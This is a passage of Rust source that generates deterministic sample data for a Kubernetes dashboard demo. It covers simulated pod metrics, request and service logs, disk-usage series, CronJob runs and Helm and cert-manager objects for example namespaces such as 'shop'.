        "redis" => (0.08, 0.22),
        _ => (0.3, 0.4),
    };
    if pod.namespace == "analytics" && !pod.stateful {
        (cpu / 4.0, memory / 4.0)
    } else {
        (cpu, memory)
    }
}

/// The demo templates' CPU request (millicores) and memory limit (bytes).
fn room(stateful: bool) -> (f64, f64) {
    if stateful {
        (250.0, 1024.0 * MIB)
    } else {
        (100.0, 256.0 * MIB)
    }
}

/// FNV-1a of `text`.
fn hash(text: &str) -> u64 {
    text.bytes().fold(0xCBF2_9CE4_8422_2325, |h, b| {
        (h ^ u64::from(b)).wrapping_mul(0x0100_0000_01B3)
    })
}

/// Numbers from 0 to 1, the same sequence for the same seed (`SplitMix64`).
struct Noise(u64);

impl Noise {
    fn new(seed: &str) -> Self {
        Self(hash(seed))
    }

    #[expect(
        clippy::cast_precision_loss,
        reason = "53 bits of a random number are plenty for sample data"
    )]
    fn next(&mut self) -> f64 {
        self.0 = self.0.wrapping_add(0x9E37_79B9_7F4A_7C15);
        let mut z = self.0;
        z = (z ^ (z >> 30)).wrapping_mul(0xBF58_476D_1CE4_E5B9);
        z = (z ^ (z >> 27)).wrapping_mul(0x94D0_49BB_1331_11EB);
        ((z ^ (z >> 31)) >> 11) as f64 / (1_u64 << 53) as f64
    }
}

/// A demo pod, as the sample store knows it.
#[derive(Debug, Clone)]
struct DemoPod {
    namespace: String,
    name: String,
    app: String,
    stateful: bool,
    ready: bool,
    restarts: i32,
}

/// Every pod of the demo, for the sample store.
static PODS: std::sync::OnceLock<Vec<DemoPod>> = std::sync::OnceLock::new();

fn demo_pods(objects: &BTreeMap<String, NamespaceObjects>) -> Vec<DemoPod> {
    objects
        .values()
        .flat_map(|project| &project.pods)
        .map(|pod| {
            let statuses = pod
                .status
                .as_ref()
                .and_then(|s| s.container_statuses.clone())
                .unwrap_or_default();
            DemoPod {
                namespace: pod.metadata.namespace.clone().unwrap_or_default(),
                name: pod.metadata.name.clone().unwrap_or_default(),
                app: pod
                    .metadata
                    .labels
                    .as_ref()
                    .and_then(|l| l.get("app"))
                    .cloned()
                    .unwrap_or_default(),
                stateful: zeabur_graph::OwnerGraph::references(&pod.metadata)
                    .iter()
                    .any(owned_by::<StatefulSet>),
                ready: pod.status.as_ref().and_then(|s| s.phase.as_deref()) == Some("Running")
                    && !statuses.is_empty()
                    && statuses.iter().all(|c| c.ready),
                restarts: statuses.iter().map(|c| c.restart_count).sum(),
            }
        })
        .collect()
}

/// The last fourteen nights of shop's report, one of which failed.
fn nightly_runs(objects: &mut BTreeMap<String, NamespaceObjects>) {
    let Some(shop) = objects.get_mut("shop") else {
        return;
    };
    shop.jobs.extend((0..14).map(|night| {
        let started = 7 * 60 + night * 24 * 60;
        let seconds = 38 + (night * 7) % 11 + if night == 6 { 74 } else { 0 };
        let failed = night == 9;
        let ended = minutes_ago(started)
            .parse::<Timestamp>()
            .and_then(|t| t.checked_add(SignedDuration::from_secs(seconds)))
            .map_or_default(|t| t.to_string());
        let condition =
            |kind: &str| json!([{"type": kind, "status": "True", "lastTransitionTime": ended}]);
        from(json!({
            "metadata": {"name": format!("nightly-report-{}", 29_350_200 - night * 1440),
                "namespace": "shop", "uid": format!("job-nightly-report-{night}"),
                "creationTimestamp": minutes_ago(started),
                "ownerReferences": [{"apiVersion": "batch/v1", "kind": "CronJob",
                    "name": "nightly-report", "uid": "cronjob-nightly-report",
                    "controller": true}]},
            "spec": {"template": {"spec": {"restartPolicy": "OnFailure",
                "containers": [{"name": "report", "image": "ghcr.io/example/shop-api:2.11.0"}]}}},
            "status": if failed {
                json!({"startTime": minutes_ago(started), "failed": 1,
                    "conditions": condition("Failed")})
            } else {
                json!({"startTime": minutes_ago(started), "completionTime": ended,
                    "succeeded": 1, "conditions": condition("Complete")})
            }
        }))
    }));
}

/// metrics-server's `PodMetrics` for every running, ready pod: it has no sample of the others.
fn pod_metrics(pods: &[DemoPod]) -> Vec<DynamicObject> {
    pods.iter()
        .filter(|pod| pod.ready)
        .map(|pod| {
            let (cpu_request, memory_limit) = room(pod.stateful);
            let (cpu_share, memory_share) = shares(pod);
            let mut noise = Noise::new(&format!("live:{}", pod.name));
            let cpu = cpu_request * cpu_share * noise.next().mul_add(0.6, 0.7);
            let memory = if pod.name == "api-5f6b7-q8r1s" {
                240.0 * MIB
            } else {
                memory_limit * memory_share * noise.next().mul_add(0.04, 0.95)
            };
            let mut containers = vec![json!({"name": pod.app, "usage": {
                "cpu": format!("{:.0}n", cpu * 1e6),
                "memory": format!("{:.0}Ki", memory / 1024.0)
            }})];
            // The container without a memory limit, whose suggested limit rests on its use.
            if pod.namespace == "shop" && pod.app == "db" {
                containers.push(json!({"name": "backup-agent",
                    "usage": {"cpu": "3m", "memory": "190Mi"}}));
            }
            from(json!({
                "apiVersion": "metrics.k8s.io/v1beta1", "kind": "PodMetrics",
                "metadata": {"name": pod.name, "namespace": pod.namespace},
                "timestamp": minutes_ago(0), "window": "15.012s", "containers": containers
            }))
        })
        .collect()
}

/// The service a pod pattern of `zeabur_modules::prometheus_api::pod_pattern` names.
fn pattern_name(pattern: &str) -> &str {
    [
        "-[a-z0-9]{1,10}-[a-z0-9]{5}",
        "-[0-9]+-[a-z0-9]{5}",
        "-[0-9]+",
        "-[a-z0-9]{5}",
    ]
    .iter()
    .find_map(|suffix| pattern.strip_suffix(suffix))
    .unwrap_or(pattern)
}

/// Whether `pod` is `set` with an ordinal, as an operator names a database's pods.
fn is_member(pod: &str, set: &str) -> bool {
    pod.rsplit_once('-')
        .is_some_and(|(name, ordinal)| name == set && ordinal.parse::<u32>().is_ok())
}

/// The text of `promql` between `start` and the next `"`.
fn label<'a>(promql: &'a str, start: &str) -> &'a str {
    promql
        .split_once(start)
        .and_then(|(_, rest)| rest.split_once('"'))
        .map_or("", |(value, _)| value)
}

/// A pod's samples over a range: when it existed, and its values.
struct Run {
    name: String,
    from: i64,
    to: i64,
    pod: DemoPod,
}

/// What the sample store answers: Zeabur's probe, and its range queries for the demo's pods.
/// `ZEABUR_DEMO_FORBID=services/proxy` refuses it, as kube-apiserver does without the right.
#[expect(
    clippy::cast_precision_loss,
    reason = "Unix seconds and indexes are far below 2^52"
)]
#[expect(
    clippy::cast_possible_truncation,
    reason = "sample restart times, rounded to a second"
)]
fn store(path: &str) -> Result<Value, Status> {
    if std::env::var("ZEABUR_DEMO_FORBID")
        .is_ok_and(|list| list.split(',').any(|r| r == "services/proxy"))
    {
        return Err(Status::new(
            403,
            "Forbidden",
            "services \"vmsingle-vm-victoria-metrics-k8s-stack:8428\" is forbidden: User \
             \"zeabur:alice\" cannot get resource \"services/proxy\" in API group \"\" in \
             the namespace \"observability\"",
        ));
    }
    let (route, query) = path.split_once('?').unwrap_or((path, ""));
    if route == "/api/v1/status/buildinfo" {
        return Ok(json!({"status": "success", "data": {"version": "1.153.0"}}));
    }
    let params: BTreeMap<String, String> = form_urlencoded::parse(query.as_bytes())
        .map(|(k, v)| (k.into_owned(), v.into_owned()))
        .collect();
    let number = |key: &str| {
        params
            .get(key)
            .and_then(|v| v.parse::<i64>().ok())
            .unwrap_or(0)
    };
    let (start, end, step) = (number("start"), number("end"), number("step").max(1));
    let promql = params.get("query").map_or("", String::as_str);
    let namespace = label(promql, "namespace=\"");
    if promql.contains("probe_") {
        let end = end.max(number("time"));
        return Ok(uptime_samples(namespace, promql, start, end, step));
    }
    if promql.contains("service_request") {
        return Ok(requests(
            promql,
            start,
            number("end").max(number("time")),
            step,
        ));
    }
    if route == zeabur_modules::prometheus_api::QUERY {
        let result: Vec<&Value> = DISKS
            .get()
            .into_iter()
            .flatten()
            .filter(|s| {
                let name = s
                    .pointer("/metric/__name__")
                    .and_then(Value::as_str)
                    .unwrap_or_default();
                (promql.contains("node_filesystem") && name.starts_with("node_filesystem"))
                    || (promql.contains("kubelet_volume_stats")
                        && name.starts_with("kubelet_volume_stats")
                        && (namespace.is_empty()
                            || s.pointer("/metric/namespace").and_then(Value::as_str)
                                == Some(namespace)))
            })
            .collect();
        return Ok(
            json!({"status": "success", "data": {"resultType": "vector", "result": result}}),
        );
    }
    let service = pattern_name(label(promql, "pod=~\"")).replace("[.]", ".");
    let rollout = end - 30 * 3600;
    let mut runs = Vec::new();
    for (i, pod) in PODS
        .get()
        .into_iter()
        .flatten()
        .filter(|p| p.namespace == namespace && (p.app == service || is_member(&p.name, &service)))
        .enumerate()
    {
        let rolled = !pod.stateful && start < rollout;
        runs.push(Run {
            name: pod.name.clone(),
            from: if rolled { rollout } else { i64::MIN },
            to: end,
            pod: pod.clone(),
        });
        if rolled {
            let tail = format!("{:05x}", hash(&format!("old:{}", pod.name)) % 0xF_FFFF);
            runs.push(Run {
                name: format!("{service}-5b1a{i}-{tail}"),
                from: i64::MIN,
                to: rollout,
                pod: pod.clone(),
            });
        }
    }
    let leaks = service == "worker";
    let period = 9 * 3600;
    let result: Vec<Value> = runs
        .iter()
        .map(|run| {
            let (cpu_request, memory_limit) = room(run.pod.stateful);
            let (cpu_share, memory_share) = shares(&run.pod);
            let mut noise = Noise::new(&format!("history:{}:{}", run.name, end - start));
            let phase = (Noise::new(&format!("phase:{}", run.name)).next() * period as f64) as i64;
            let mut walk: f64 = 1.0;
            let restarted: Vec<i64> = (0..run.pod.restarts.min(4))
                .map(|r| {
                    let ago =
                        (f64::from(r).mul_add(0.3, 0.15) * (end - start).min(86_400) as f64) as i64;
                    (end - ago) / step * step
                })
                .collect();
            let mut values = Vec::new();
            for t in (start..=end).step_by(usize::try_from(step).unwrap_or(1)) {
                if t < run.from || t > run.to || (!run.pod.ready && t > end - 40 * 60) {
                    continue;
                }
                walk = (noise.next() - 0.5).mul_add(0.25, walk).clamp(0.3, 1.8);
                let daily = 0.35_f64.mul_add(
                    ((t % 86_400) as f64 / 86_400.0)
                        .mul_add(std::f64::consts::TAU, -1.2)
                        .sin(),
                    1.0,
                );
                let cycle = (t + phase) / period;
                let killed = leaks && (t - step + phase) / period != cycle;
                let value = if promql.contains("container_cpu_usage_seconds_total") {
                    cpu_request * cpu_share * walk * daily / 1000.0
                } else if promql.contains("container_memory_working_set_bytes") {
                    if leaks {
                        let into = ((t + phase) % period) as f64 / period as f64;
                        memory_limit * into.mul_add(0.64, 0.35) * noise.next().mul_add(0.03, 0.98)
                    } else {
                        memory_limit
                            * memory_share
                            * noise.next().mul_add(0.08, 0.9)
                            * daily.mul_add(0.05, 0.97)
                    }
                } else if promql.contains("OOMKilled") {
                    f64::from(u8::from(killed))
                } else {
                    f64::from(u8::from(killed || (!leaks && restarted.contains(&t))))
                };
                values.push(json!([t, value.to_string()]));
            }
            json!({"metric": {"pod": run.name}, "values": values})
        })
        .collect();
    Ok(json!({"status": "success", "data": {"resultType": "matrix", "result": result}}))
}

/// The sample store's answers about requests: a daily curve, and a burst of 5xx with slower answers
/// half an hour ago. A service without a ready replica has answered with 5xx for ten minutes.
#[expect(
    clippy::cast_precision_loss,
    reason = "Unix seconds and indexes are far below 2^52"
)]
fn requests(promql: &str, start: i64, end: i64, step: i64) -> Value {
    let service = label(promql, "service=~\"");
    let instant = |result: Value| json!({"status": "success", "data": {"resultType": "vector", "result": result}});
    // The last minute counted: a minute shows up about two minutes late.
    let counted = end - 120;
    if promql.contains("timestamp(") {
        return instant(json!([{"metric": {}, "value": [end, counted.to_string()]}]));
    }
    let per_minute = (hash(service) % 240 + 30) as f64;
    let burst = |t: i64| (end - 36 * 60..end - 28 * 60).contains(&t);
    let namespace = label(promql, "namespace=\"");
    let mut pods = PODS
        .get()
        .into_iter()
        .flatten()
        .filter(|p| p.namespace == namespace && p.app == service)
        .peekable();
    let down = pods.peek().is_some() && pods.all(|p| !p.ready);
    let failing = |t: i64| down && t >= end - 10 * 60;
    if start == 0 {
        return instant(json!([
            {"metric": {"quantile": "0.5"}, "value": [end, "0.038"]},
            {"metric": {"quantile": "0.95"}, "value": [end, "0.21"]},
        ]));
    }
    let series = |label: &str, name: &str, value: &dyn Fn(i64, f64) -> f64| {
        let mut noise = Noise::new(&format!("requests:{service}:{}", end - start));
        let values: Vec<Value> = (start..=counted)
            .step_by(usize::try_from(step).unwrap_or(1))
            .map(|t| {
                let daily = 0.4_f64.mul_add(
                    ((t % 86_400) as f64 / 86_400.0)
                        .mul_add(std::f64::consts::TAU, -1.2)
                        .sin(),
                    1.0,
                );
                let wobble = noise.next().mul_add(0.3, 0.85);
                json!([t, value(t, daily * wobble).to_string()])
            })
            .collect();
        json!({"metric": {label: name}, "values": values})
    };
    let all = per_minute * (step as f64 / 60.0);
    let result = if promql.contains("service_requests_counted") {
        json!([series("namespace", namespace, &|_, _| 1.0)])
    } else if promql.contains("service_requests{") {
        json!([
            series("code", "2xx", &|t, w| if failing(t) {
                0.0
            } else {
                (all * w).round()
            }),
            series("code", "5xx", &|t, w| if failing(t) {
                (all * w).round()
            } else if burst(t) {
                (all * w * 0.12).round()
            } else {
                0.0
            }),
        ])
    } else {
        json!([
            series("quantile", "0.5", &|t, w| if burst(t) {
                0.09
            } else {
                0.035
            } * w),
            series("quantile", "0.95", &|t, w| if burst(t) {
                0.9
            } else {
                0.18
            } * w),
        ])
    };
    json!({"status": "success", "data": {"resultType": "matrix", "result": result}})
}

/// One request of the sample store: `ended` is when Traefik wrote its line.
struct SampleRequest {
    ended: Timestamp,
    seconds: f64,
    method: &'static str,
    path: &'static str,
    status: u16,
    client: &'static str,
    response_bytes: u64,
}

/// Method, path, status code, usual seconds.
const PAGES: [(&str, &str, u16, f64); 10] = [
    ("GET", "/", 200, 0.03),
    ("GET", "/products", 200, 0.05),
    ("GET", "/products/ceramic-mug-350ml", 200, 0.06),
    ("GET", "/api/cart", 200, 0.02),
    ("POST", "/api/cart/items", 201, 0.05),
    ("GET", "/assets/app-4f1c.js", 304, 0.004),
    ("GET", "/api/orders/10482", 200, 0.08),
    ("GET", "/favicon.ico", 404, 0.003),
    ("POST", "/api/checkout", 200, 0.4),
    (
        "GET",
        "/collections/summer-2026/table-and-kitchen/handmade-ceramics",
        200,
        0.09,
    ),
];
const VISITORS: [&str; 5] = [
    "203.0.113.24",
    "198.51.100.7",
    "203.0.113.180",
    "192.0.2.61",
    "2001:db8:41::9f",
];

/// The requests to `service` that ended from `start` to `end`, oldest first, in step with the
/// charts of [`requests`]. The sample store keeps the last 6 hours.
#[expect(
    clippy::cast_precision_loss,
    clippy::cast_possible_truncation,
    clippy::cast_sign_loss,
    reason = "sample numbers are small and not negative"
)]
fn sample_requests(service: &str, start: Timestamp, end: Timestamp) -> Vec<SampleRequest> {
    let now = clock().as_second();
    let per_minute = (hash(service) % 240 + 30) as f64;
    let first = start.as_second().max(now - 6 * 3_600).div_euclid(60);
    let last = end.as_second().min(now).div_euclid(60);
    (first..=last)
        .flat_map(|minute| {
            let at = minute * 60;
            let mut noise = Noise::new(&format!("request:{service}:{minute}"));
            let daily = 0.4_f64.mul_add(
                ((at % 86_400) as f64 / 86_400.0)
                    .mul_add(std::f64::consts::TAU, -1.2)
                    .sin(),
                1.0,
            );
            let burst = (now - 36 * 60..now - 28 * 60).contains(&at);
            let count = (per_minute * daily * noise.next().mul_add(0.3, 0.85)) as usize;
            let mut requests: Vec<SampleRequest> = (0..count)
                .filter_map(|_| {
                    let page = noise.next() * PAGES.len() as f64;
                    let &(method, path, status, usual) = PAGES.get(page as usize)?;
                    let visitor = noise.next() * VISITORS.len() as f64;
                    let ended = at * 1000 + (noise.next() * 60_000.0) as i64;
                    let mut request = SampleRequest {
                        ended: Timestamp::from_millisecond(ended).unwrap_or_default(),
                        seconds: usual * noise.next().mul_add(1.6, 0.5),
                        method,
                        path,
                        status,
                        client: VISITORS.get(visitor as usize)?,
                        response_bytes: noise.next().mul_add(48_000.0, 300.0) as u64,
                    };
                    if burst && noise.next() < 0.12 {
                        request.method = "POST";
                        request.path = "/api/checkout";
                        request.status = 504;
                        request.seconds = noise.next().mul_add(0.09, 30.0);
                        request.response_bytes = 162;
                    }
                    Some(request)
                })
                .collect();
            requests.sort_by_key(|request| request.ended);
            requests
        })
        .filter(|request| request.ended >= start && request.ended < end)
        .collect()
}

/// The sample log store: Traefik's lines about requests, and what services wrote while they
/// answered them. It knows only the queries Zeabur writes.
#[expect(
    clippy::unnecessary_wraps,
    reason = "a `ProxyTextAnswer`, which may fail"
)]
fn log_store(path_and_query: &str) -> Result<String, Status> {
    let query = path_and_query
        .split_once('?')
        .map_or("", |(_, query)| query);
    let asked: BTreeMap<String, String> = form_urlencoded::parse(query.as_bytes())
        .into_owned()
        .collect();
    let text = |key: &str| asked.get(key).map_or("", String::as_str);
    let time = |key: &str| text(key).parse().unwrap_or_else(|_| clock());
    let (start, end) = (time("start"), time("end"));
    let limit = text("limit").parse().unwrap_or(usize::MAX);
    let logsql = text("query");
    let lines = if logsql.contains("KubernetesServiceName") {
        request_lines(logsql, start, end, limit)
    } else {
        service_lines(logsql, start, end, limit)
    };
    Ok(lines
        .iter()
        .flat_map(|line| [line.to_string(), "\n".to_owned()])
        .collect())
}

/// What follows `before` in `logsql`, up to the first character that is no digit.
fn number(logsql: &str, before: &str) -> Option<u64> {
    let (_, rest) = logsql.split_once(before)?;
    rest.split(|c: char| !c.is_ascii_digit())
        .next()?
        .parse()
        .ok()
}

fn request_lines(logsql: &str, start: Timestamp, end: Timestamp, limit: usize) -> Vec<Value> {
    let service = label(logsql, "KubernetesServiceName:in(\"");
    let host = format!(
        "{}.example.com",
        label(logsql, "KubernetesServiceNamespace:=\"")
    );
    let class = number(logsql, "DownstreamStatus:>=").map(|code| code / 100);
    let slower = number(logsql, "Duration:>").map(std::time::Duration::from_nanos);
    let search = label(logsql, "request:*\"");
    let found = sample_requests(service, start, end)
        .into_iter()
        .rev()
        .filter(|request| {
            class.is_none_or(|class| u64::from(request.status) / 100 == class)
                && slower.is_none_or(|slower| request.seconds > slower.as_secs_f64())
                && format!("{} {}", request.method, request.path)
                    .to_lowercase()
                    .contains(search)
        });
    if logsql.contains("stats by") {
        let mut counts: BTreeMap<u16, u64> = BTreeMap::new();
        for request in found {
            *counts.entry(request.status).or_default() += 1;
        }
        return counts
            .iter()
            .map(|(status, requests)| {
                json!({"DownstreamStatus": status.to_string(), "requests": requests.to_string()})
            })
            .collect();
    }
    found
        .take(limit)
        .map(|request| {
            let duration = SignedDuration::from_secs_f64(request.seconds);
            json!({
                "_time": request.ended,
                "StartUTC": request.ended - duration,
                "Duration": duration.as_nanos().to_string(),
                "DownstreamStatus": request.status.to_string(),
                "RequestMethod": request.method,
                "RequestHost": host,
                "RequestPath": request.path,
                "RequestProtocol": "HTTP/2.0",
                "ClientHost": request.client,
                "RequestContentSize": if request.method == "POST" { "218" } else { "0" },
                "DownstreamContentSize": request.response_bytes.to_string(),
            })
        })
        .collect()
}

/// A service's own lines: one per request, and for one that failed, why. `worker` answers no
/// requests and writes a line per receipt.
fn service_lines(logsql: &str, start: Timestamp, end: Timestamp, limit: usize) -> Vec<Value> {
    let service = label(logsql, "kubernetes.pod_name:~\"^")
        .split("-[")
        .next()
        .unwrap_or_default();
    let line = |at: Timestamp, message: String| {
        let replica = if hash(&message) % 2 == 0 {
            "abcde"
        } else {
            "fghij"
        };
        json!({
            "_time": at,
            "_msg": message,
            "kubernetes.pod_name": format!("{service}-7c9d8-{replica}"),
            "kubernetes.container_name": "app",
        })
    };
    let until = end + SignedDuration::from_secs(60);
    let mut lines: Vec<(Timestamp, Value)> = sample_requests(service, start, until)
        .into_iter()
        .enumerate()
        .flat_map(|(i, request)| {
            let began = request.ended - SignedDuration::from_secs_f64(request.seconds);
            let milliseconds = (request.seconds * 1000.0).ceil();
            if service == "worker" {
                let message = format!("level=info msg=\"receipt sent\" order={} ms={milliseconds}", 10_400 + i);
                return vec![(request.ended, line(request.ended, message))];
            }
            if request.status < 500 {
                let message = format!(
                    "level=info msg=\"{} {}\" status={} ms={milliseconds}",
                    request.method, request.path, request.status
                );
                return vec![(request.ended, line(request.ended, message))];
            }
            let order = 10_400 + i;
            let failed = "checkout failed: dial tcp 10.43.88.12:8080: i/o timeout";
            [
                (0, format!("level=info msg=\"checkout started\" order={order}")),
                (10, format!("level=warn msg=\"payments did not answer, retrying\" order={order} attempt=1")),
                (20, format!("level=warn msg=\"payments did not answer, retrying\" order={order} attempt=2")),
                (30, format!("level=error msg=\"{failed}\" order={order}")),
            ]
            .into_iter()
            .map(|(after, message)| {
                let at = began + SignedDuration::from_secs(after);
                (at, line(at, message))
            })
            .collect()
        })
        .filter(|(at, _)| *at >= start && *at < end)
        .collect();
    lines.sort_by_key(|(at, _)| std::cmp::Reverse(*at));
    lines
        .into_iter()
        .take(limit)
        .map(|(_, line)| line)
        .collect()
}

const GIB: u64 = 1 << 30;

/// The sample store's disk series, as an instant query's results.
static DISKS: std::sync::OnceLock<Vec<Value>> = std::sync::OnceLock::new();

/// One series of an instant query's answer.
fn sample(name: &str, labels: &Value, value: u64) -> Value {
    let mut metric = labels.as_object().cloned().unwrap_or_default();
    metric.insert("__name__".to_owned(), json!(name));
    json!({"metric": metric, "value": [clock().as_second(), value.to_string()]})
}

/// The kubelet's series of one claim's volume, `percent` full.
fn volume(namespace: &str, claim: &str, node: &str, capacity: u64, percent: u64) -> [Value; 3] {
    let used = capacity / 100 * percent;
    let labels = json!({"namespace": namespace, "persistentvolumeclaim": claim, "node": node});
    [
        sample("kubelet_volume_stats_capacity_bytes", &labels, capacity),
        sample("kubelet_volume_stats_used_bytes", &labels, used),
        sample(
            "kubelet_volume_stats_available_bytes",
            &labels,
            capacity - used,
        ),
    ]
}

const METRICS_CLAIM: &str = "victoria-metrics";

/// The disk series the sample store holds: each node's filesystem, the volume of each database an
/// operator runs, and the volume of each StatefulSet pod (which this also mounts in the pod, from
/// its claim `<template>-<pod>`). The small control plane's disk and shop's database volume are
/// nearly full.
fn disks(objects: &mut BTreeMap<String, NamespaceObjects>) -> Vec<Value> {
    let mut series = Vec::new();
    for (namespace, objects) in objects.iter_mut() {
        let templates: BTreeMap<String, (String, u64)> = objects
            .stateful_sets
            .iter()
            .filter_map(|set| {
                let template = set
                    .spec
                    .as_ref()?
                    .volume_claim_templates
                    .as_ref()?
                    .first()?;
                let size = template
                    .spec
                    .as_ref()?
                    .resources
                    .as_ref()?
                    .requests
                    .as_ref()?
                    .get("storage")?;
                Some((
                    set.metadata.name.clone()?,
                    (
                        template.metadata.name.clone()?,
                        zeabur_core::quantity::bytes(&size.0)?,
                    ),
                ))
            })
            .collect();
        for pod in &mut objects.pods {
            let owner = zeabur_graph::OwnerGraph::references(&pod.metadata)
                .iter()
                .find(|o| owned_by::<StatefulSet>(o))
                .map(|o| o.name.clone());
            let (Some(owner), Some(name), Some(spec)) =
                (owner, pod.metadata.name.clone(), pod.spec.as_mut())
            else {
                continue;
            };
            let Some((template, capacity)) = templates.get(&owner).cloned() else {
                continue;
            };
            let claim = format!("{template}-{name}");
            spec.volumes = Some(vec![from(
                json!({"name": template, "persistentVolumeClaim": {"claimName": claim}}),
            )]);
            let percent: u64 = if namespace == "shop" && owner == "db" {
                93
            } else {
                12 + claim.bytes().map(u64::from).sum::<u64>() % 40
            };
            series.extend(volume(
                namespace,
                &claim,
                spec.node_name.as_deref().unwrap_or_default(),
                capacity,
                percent,
            ));
        }
        for claim in &objects.persistent_volume_claims {
            let database = zeabur_graph::OwnerGraph::references(&claim.metadata)
                .iter()
                .any(|o| owned_by_kind(o, "postgresql.cnpg.io", "Cluster"));
            let size = claim
                .spec
                .as_ref()
                .and_then(|spec| spec.resources.as_ref()?.requests.as_ref()?.get("storage"))
                .and_then(|size| zeabur_core::quantity::bytes(&size.0));
            if let (true, Some(name), Some(capacity)) = (database, &claim.metadata.name, size) {
                series.extend(volume(namespace, name, "vps-1", capacity, 62));
            }
        }
    }
    series.extend(volume(
        "observability",
        METRICS_CLAIM,
        "vps-2",
        20 * GIB,
        39,
    ));
    for (node, size, used) in [("vps-1", 40, 35), ("vps-2", 160, 61), ("vps-3", 160, 72)] {
        let (size, used) = (size * GIB, used * GIB);
        let labels = json!({"node": node, "mountpoint": "/", "fstype": "ext4"});
        series.extend([
            sample("node_filesystem_size_bytes", &labels, size),
            sample("node_filesystem_free_bytes", &labels, size - used),
            sample("node_filesystem_avail_bytes", &labels, size - used),
        ]);
    }
    series
}

/// The `HelmChart` that the components page writes for a release, and its Helm name and namespace.
fn component_chart(component: &str, release: &str) -> (DynamicObject, String, String) {
    use zeabur_catalog_engine::steps::{ChartRelease, chart_object, dynamic, label_release};

    let catalog = zeabur_catalog::api::fixture().expect("demo catalog");
    let file = catalog.components.get(component).expect("a component");
    let release = file
        .declaration
        .release(release)
        .and_then(zeabur_catalog::format::component::Release::helm)
        .expect("a chart release");
    let mut chart = chart_object(
        &ChartRelease {
            name: release.helm_name(),
            namespace: &release.namespace,
            chart: &release.chart,
            repo: release.repo.as_deref(),
            version: &release.version,
        },
        &release.values,
    )
    .expect("the values of the release");
    label_release(&mut chart.metadata, &file.id, &release.name);
    (
        from_typed(dynamic(&chart).expect("HelmChart")),
        release.helm_name().to_owned(),
        release.namespace.clone(),
    )
}

/// `ZEABUR_DEMO_BUILDER`: Zeabur Builder as the components page installs it, whose buildkitd for
/// `blog` runs on vps-2.
fn builder_install(s: &mut State) {
    let (chart, _, namespace) = component_chart("zeabur-builder", "builder");
    s.dynamic.push(chart);
    let daemon = "buildkitd-blog-0";
    for object in &mut s.dynamic {
        let Some(mut run) = parsed::<BuildRun>(object) else {
            continue;
        };
        if run.metadata.namespace.as_deref() == Some("blog") {
            run.status.get_or_insert_default().buildkitd_instance = Some(daemon.to_owned());
            *object = from_typed(run);
        }
    }
    let objects = s
        .objects
        .entry(namespace.clone())
        .or_insert_with(|| NamespaceObjects {
            namespace: namespace.clone(),
            ..NamespaceObjects::default()
        });
    objects.pods.push(from(json!({
        "metadata": {"name": daemon, "namespace": namespace,
                     "creationTimestamp": "2026-10-23T07:59:30Z"},
        "spec": {"nodeName": "vps-2", "containers": [{"name": "buildkitd", "image": "example"}]},
        "status": {"phase": "Running"}
    })));
}

/// `ZEABUR_DEMO_LONGHORN`: a cluster that can keep more copies.
fn longhorn_install() -> Vec<DynamicObject> {
    if std::env::var_os("ZEABUR_DEMO_LONGHORN").is_none() {
        return Vec::new();
    }
    let (chart, name, namespace) = component_chart("longhorn", "longhorn");
    vec![
        chart,
        from(json!({
            "apiVersion":"apps/v1","kind":"DaemonSet",
            "metadata":{"namespace":namespace,"name":"longhorn-manager","labels":{"app":"longhorn-manager","app.kubernetes.io/instance":name}},
            "spec":{"selector":{"matchLabels":{"app":"longhorn-manager"}},"template":{"spec":{
                "containers":[{"name":"longhorn-manager"}],"tolerations":[{"operator":"Exists"}]
            }}}
        })),
    ]
}

/// k3s's own pods in kube-system.
/// `ZEABUR_DEMO_EDITED`: Trivy Operator's `HelmChart`, whose version kubectl changed.
fn edited_chart() -> Option<DynamicObject> {
    std::env::var_os("ZEABUR_DEMO_EDITED")?;
    Some(from(json!({
        "apiVersion": "helm.cattle.io/v1", "kind": "HelmChart",
        "metadata": {"name": "trivy-operator", "namespace": "kube-system", "managedFields": [
            {"manager": "zeabur", "operation": "Apply", "apiVersion": "helm.cattle.io/v1",
             "fieldsType": "FieldsV1", "fieldsV1": {"f:spec": {"f:chart": {}}}},
            {"manager": "kubectl-edit", "operation": "Update", "apiVersion": "helm.cattle.io/v1",
             "fieldsType": "FieldsV1", "fieldsV1": {"f:spec": {"f:version": {}}}}]},
        "spec": {"chart": "trivy-operator", "version": "0.30.0", "targetNamespace": "trivy-system"}
    })))
}

/// The `ClusterIssuers`: `letsencrypt` answers HTTP-01 challenges through Traefik, and
/// `letsencrypt-dns` answers DNS-01 challenges through Cloudflare, which wildcard domains need.
fn cluster_issuers() -> Vec<DynamicObject> {
    let issuer = |name: &str, solver: Value| {
        from(json!({
            "apiVersion": "cert-manager.io/v1", "kind": "ClusterIssuer",
            "metadata": {"name": name, "resourceVersion": "7"},
            "spec": {"acme": {"server": "https://acme-v02.api.letsencrypt.org/directory",
                "email": "ops@example.com",
                "privateKeySecretRef": {"name": format!("{name}-account-key")},
                "solvers": [solver]}},
            "status": {"conditions": [{"type": "Ready", "status": "True", "reason": "ACMEAccountRegistered",
                "message": "The ACME account was registered with the ACME server"}]}
        }))
    };
    vec![
        issuer(
            "letsencrypt",
            json!({"http01": {"ingress": {"ingressClassName": "traefik"}}}),
        ),
        issuer(
            "letsencrypt-dns",
            json!({"dns01": {"cloudflare": {"apiTokenSecretRef":
                {"name": "letsencrypt-dns-dns-credentials", "key": "api-token"}}}}),
        ),
    ]
}

/// The `HelmChartConfig` CRD of K3s's helm-controller, with `spec.values` (v0.16.27 and later).
fn helm_chart_config_crd() -> DynamicObject {
    from(json!({
        "apiVersion": "apiextensions.k8s.io/v1", "kind": "CustomResourceDefinition",
        "metadata": {"name": "helmchartconfigs.helm.cattle.io", "resourceVersion": "3"},
        "spec": {
            "group": "helm.cattle.io",
            "names": {"kind": "HelmChartConfig", "plural": "helmchartconfigs"},
            "scope": "Namespaced",
            "versions": [{
                "name": "v1", "served": true, "storage": true,
                "schema": {"openAPIV3Schema": {"type": "object", "properties": {
                    "spec": {"type": "object", "properties": {
                        "valuesContent": {"type": "string"},
                        "values": {"x-kubernetes-preserve-unknown-fields": true},
                    }},
                }}},
            }],
        },
    }))
}

/// Gives each pod a `resourceVersion`, which a delete is planned against, puts it on a node
/// (control plane first) and gives the example pods the requests of their workloads.
fn place(pods: &mut [Pod]) {
    let requests = |app: &str| match app {
        "db" | "redis" => Some(("250m", "512Mi")),
        "web" | "api" | "worker" => Some(("100m", "128Mi")),
        _ => None,
    };
    for (i, pod) in pods.iter_mut().enumerate() {
        pod.metadata
            .resource_version
            .get_or_insert_with(|| "1".to_owned());
